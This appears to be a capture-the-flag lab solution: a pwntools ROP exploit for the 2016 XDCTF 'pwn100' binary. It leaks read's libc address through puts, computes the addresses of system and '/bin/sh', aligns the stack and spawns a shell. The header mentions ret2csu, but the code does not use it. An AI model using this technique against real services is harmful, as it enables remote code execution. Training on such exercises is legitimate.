# 实验2A - 中级ROP (2016 XDCTF pwn100)：利用 ret2csu 泄露 libc 地址，栈对齐后调用 system 获取 shell
from pwn import *

# 设置日志级别
context.log_level = 'info'
context.arch = 'amd64'
context.os = 'linux'

# 加载目标程序
elf = ELF('./pwn100')

# 固定地址
pop_rdi_ret = 0x400763
ret_addr = 0x400764      # 【新增】用于栈对齐的 ret 地址
puts_plt = elf.plt['puts']
read_got = elf.got['read']
main_addr = 0x4006b8

# 启动进程（本地）
io = process('./pwn100')

# ================= 第一阶段：泄露 read 真实地址 =================
log.info("Starting Stage 1: Leaking libc address...")
payload1 = b'A' * 0x48
payload1 += p64(pop_rdi_ret)
payload1 += p64(read_got)
payload1 += p64(puts_plt)
payload1 += p64(main_addr)

# 填充到 200 字节
payload1 = payload1.ljust(200, b'\x00')
io.send(payload1)

# 接收数据
io.recvuntil(b'\n')
leak = io.recvuntil(b'\n')[:-1] 
read_addr = u64(leak.ljust(8, b'\x00')) 
log.success(f"Leaked read address: {hex(read_addr)}")

# 计算 libc 基址及 system、/bin/sh
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc_base = read_addr - libc.symbols['read']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh\x00'))

log.success(f"libc base: {hex(libc_base)}")
log.success(f"system: {hex(system_addr)}")
log.success(f"/bin/sh: {hex(binsh_addr)}")


# ================= 第二阶段：Get Shell =================
log.info("Starting Stage 2: Calling system('/bin/sh')...")
payload2 = b'A' * 0x48
payload2 += p64(ret_addr)      # 【新增】栈对齐，解决 EOF 崩溃问题
payload2 += p64(pop_rdi_ret)   
payload2 += p64(binsh_addr)    
payload2 += p64(system_addr)   
payload2 = payload2.ljust(200, b'\x00')

# 发送第二阶段 payload
io.send(payload2)

# 拿到 shell，进入交互模式
io.interactive()